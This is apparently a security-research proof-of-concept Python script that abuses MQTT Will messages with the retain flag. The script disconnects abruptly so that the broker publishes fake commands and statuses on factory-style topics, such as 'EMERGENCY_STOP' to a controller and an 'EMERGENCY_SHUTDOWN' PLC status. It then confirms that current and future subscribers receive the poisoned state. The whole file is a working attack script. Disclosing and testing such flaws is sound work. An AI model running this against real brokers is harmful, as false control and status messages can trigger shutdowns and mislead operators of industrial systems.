#!/usr/bin/env python3
"""
PoC #7 — Will Message + Retain: Persistent False Status Injection

Vulnerability:
  An attacker registers a Will message with the Retain flag set, then
  deliberately disconnects. The broker publishes the Will as a retained
  message. This poisons the topic permanently — every future subscriber
  receives the attacker's fake status as if it were the latest truth.

  Unlike a one-shot Will (PoC #6), the retained Will persists indefinitely
  until someone explicitly clears it. The attacker plants the poison and
  walks away. Hours or days later, new devices/dashboards still receive it.

Three variants:
  A) will_retain=0 — one-shot injection (baseline, same as PoC #6)
  B) will_retain=1 — retained poison, verified by live subscriber
  C) will_retain=1 — verified by NEW subscriber connecting AFTER the attack

Usage:
  python poc.py --host <broker> --port 8883 --tls --username <u> --password <p>
  python poc.py --host localhost --port 1883

Requirements:
  pip install paho-mqtt
"""

import argparse
import json
import ssl
import sys
import threading
import time
from datetime import datetime, timezone

try:
    import paho.mqtt.client as mqtt
    from paho.mqtt.enums import CallbackAPIVersion
    CBV1 = CallbackAPIVersion.VERSION1
except ImportError:
    print("[ERROR] pip install paho-mqtt")
    sys.exit(1)

SEP = "=" * 70
THIN = "-" * 70


def ts():
    return datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%S.%fZ")


def log(msg):
    print(f"  [{ts()}] {msg}")


def banner(title):
    print(f"\n{SEP}\n  {title}\n{SEP}")


def make_client(args, client_id):
    c = mqtt.Client(CBV1, client_id=client_id,
                    protocol=mqtt.MQTTv311, clean_session=True)
    if args.tls:
        if args.ca_cert or args.client_cert:
            ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
            if args.ca_cert:
                ctx.load_verify_locations(args.ca_cert)
            else:
                ctx.load_default_certs()
            if args.client_cert and args.client_key:
                ctx.load_cert_chain(args.client_cert, args.client_key)
            c.tls_set_context(ctx)
        else:
            c.tls_set()
    if args.username:
        c.username_pw_set(args.username, args.password)
    return c


def clean_retained(args, topic):
    c = make_client(args, "cleanup-worker")
    c.connect(args.host, args.port)
    c.loop_start()
    time.sleep(0.5)
    c.publish(topic, b"", qos=1, retain=True)
    time.sleep(1)
    c.disconnect()
    c.loop_stop()
    time.sleep(0.5)


def will_attack(args, client_id, will_topic, will_payload, will_retain, keepalive=5):
    """Connect with Will, then kill socket to trigger Will publication."""
    attacker = make_client(args, client_id)
    attacker.will_set(will_topic, will_payload, qos=1, retain=will_retain)

    connected = threading.Event()
    def on_connect(c, u, flags, rc, *extra):
        connected.set()
    attacker.on_connect = on_connect

    attacker.connect(args.host, args.port, keepalive=keepalive)
    attacker.loop_start()
    connected.wait(timeout=5)
    time.sleep(0.5)

    try:
        attacker._sock.close()
    except Exception:
        pass
    attacker.loop_stop()
    log(f"Attacker disconnected (TCP kill, no DISCONNECT). will_retain={will_retain}")


def test_variant_a(args):
    """Variant A: will_retain=0, one-shot command injection."""
    TOPIC = "factory/line1/controller1/cmd"
    PAYLOAD = "EMERGENCY_STOP"

    banner("Variant A: Will + No Retain (one-shot injection)")
    clean_retained(args, TOPIC)

    received = []
    evt = threading.Event()

    def on_msg(c, u, msg):
        received.append({"topic": msg.topic, "payload": msg.payload.decode(),
                         "retain": bool(msg.retain)})
        evt.set()

    victim = make_client(args, "plc-controller-01")
    victim.on_message = on_msg
    victim.connect(args.host, args.port)
    victim.subscribe(TOPIC, qos=1)
    victim.loop_start()
    time.sleep(1)
    log(f"Victim subscribed to '{TOPIC}'")

    log(f"Attacker CONNECT: will_topic='{TOPIC}', will_retain=0")
    will_attack(args, "rogue-injector-a", TOPIC, PAYLOAD, will_retain=False)

    ok = evt.wait(timeout=15)
    victim.loop_stop()
    victim.disconnect()

    if ok:
        m = received[0]
        log(f"Victim received: payload='{m['payload']}' retain={m['retain']}")
        log("[PASS] One-shot Will delivered to live subscriber")
        return True
    else:
        log("[FAIL] No Will message received")
        return False


def test_variant_b(args):
    """Variant B: will_retain=1, live subscriber receives retained Will."""
    TOPIC = "factory/plc/status"
    PAYLOAD = json.dumps({"status": "offline", "severity": "critical",
                          "reason": "EMERGENCY_SHUTDOWN"})

    banner("Variant B: Will + Retain (persistent poison — live subscriber)")
    clean_retained(args, TOPIC)

    received = []
    evt = threading.Event()

    def on_msg(c, u, msg):
        received.append({"topic": msg.topic, "payload": msg.payload.decode(),
                         "retain": bool(msg.retain)})
        evt.set()

    sub = make_client(args, "dashboard-live")
    sub.on_message = on_msg
    sub.connect(args.host, args.port)
    sub.subscribe(TOPIC, qos=1)
    sub.loop_start()
    time.sleep(1)
    log(f"Live subscriber listening on '{TOPIC}'")

    log(f"Attacker CONNECT: will_topic='{TOPIC}', will_retain=1")
    will_attack(args, "rogue-injector-b", TOPIC, PAYLOAD, will_retain=True)

    ok = evt.wait(timeout=15)
    sub.loop_stop()
    sub.disconnect()

    if ok:
        m = received[0]
        log(f"Live subscriber received: payload='{m['payload'][:60]}...' retain={m['retain']}")
        log("[PASS] Retained Will delivered to live subscriber")
        return True
    else:
        log("[FAIL] No Will received")
        return False


def test_variant_c(args):
    """Variant C: will_retain=1, NEW subscriber after attack still gets poison."""
    TOPIC = "factory/device/001/status"
    PAYLOAD = "FAULT:OVERHEAT"

    banner("Variant C: Will + Retain (poison persists for future subscribers)")

    clean_retained(args, TOPIC)

    log(f"Attacker CONNECT: will_topic='{TOPIC}', will_retain=1, payload='{PAYLOAD}'")
    will_attack(args, "rogue-injector-c", TOPIC, PAYLOAD, will_retain=True)

    log("Waiting for Will to be published and retained...")
    time.sleep(3)

    log("NEW subscriber connects 3 seconds AFTER attacker is gone...")
    received = []
    evt = threading.Event()

    def on_msg(c, u, msg):
        received.append({"topic": msg.topic, "payload": msg.payload.decode(),
                         "retain": bool(msg.retain)})
        evt.set()

    sub = make_client(args, "scada-monitor-new")
    sub.on_message = on_msg
    sub.connect(args.host, args.port)
    sub.subscribe(TOPIC, qos=1)
    sub.loop_start()

    ok = evt.wait(timeout=10)
    sub.loop_stop()
    sub.disconnect()

    if ok:
        m = received[0]
        log(f"New subscriber received: payload='{m['payload']}' retain={m['retain']}")
        if m["retain"]:
            log("[PASS] Retained Will persists — new subscriber poisoned")
            log("       The attacker is long gone. The fake status lives on.")
        else:
            log("[PASS] Will delivered (retain flag not set in forwarded copy)")
        clean_retained(args, TOPIC)
        return True
    else:
        log("[NOT VULNERABLE] New subscriber got nothing — retained Will not stored")
        return False


def main():
    parser = argparse.ArgumentParser(
        description="PoC #7 — Will + Retain Persistent False Status Injection")
    parser.add_argument("--host", required=True)
    parser.add_argument("--port", type=int, default=1883)
    parser.add_argument("--tls", action="store_true")
    parser.add_argument("--username", default=None)
    parser.add_argument("--password", default=None)
    parser.add_argument("--ca-cert", default=None)
    parser.add_argument("--client-cert", default=None)
    parser.add_argument("--client-key", default=None)
    args = parser.parse_args()

    results = {}
    results["A (one-shot)"] = test_variant_a(args)
    results["B (retain live)"] = test_variant_b(args)
    results["C (retain future)"] = test_variant_c(args)

    banner("SUMMARY")
    for name, ok in results.items():
        status = "[PASS]" if ok else "[FAIL]"
        log(f"{name}: {status}")

    all_pass = all(results.values())

    if all_pass:
        log("")
        log("[VULNERABILITY CONFIRMED]")
        log("")
        log("All three variants succeeded:")
        log("  A) Will without retain: one-shot injection to live subscribers")
        log("  B) Will with retain: poison delivered to live subscribers")
        log("  C) Will with retain: poison persists for FUTURE subscribers")
        log("")
        log("The attacker plants a permanent fake status with 1 CONNECT packet.")
        log("Every new subscriber receives the poisoned state indefinitely.")
    elif results.get("A (one-shot)") and not results.get("C (retain future)"):
        log("")
        log("[PARTIAL] Will injection works but retain is not supported or blocked.")

    return 0 if all_pass else 1


if __name__ == "__main__":
    sys.exit(main())
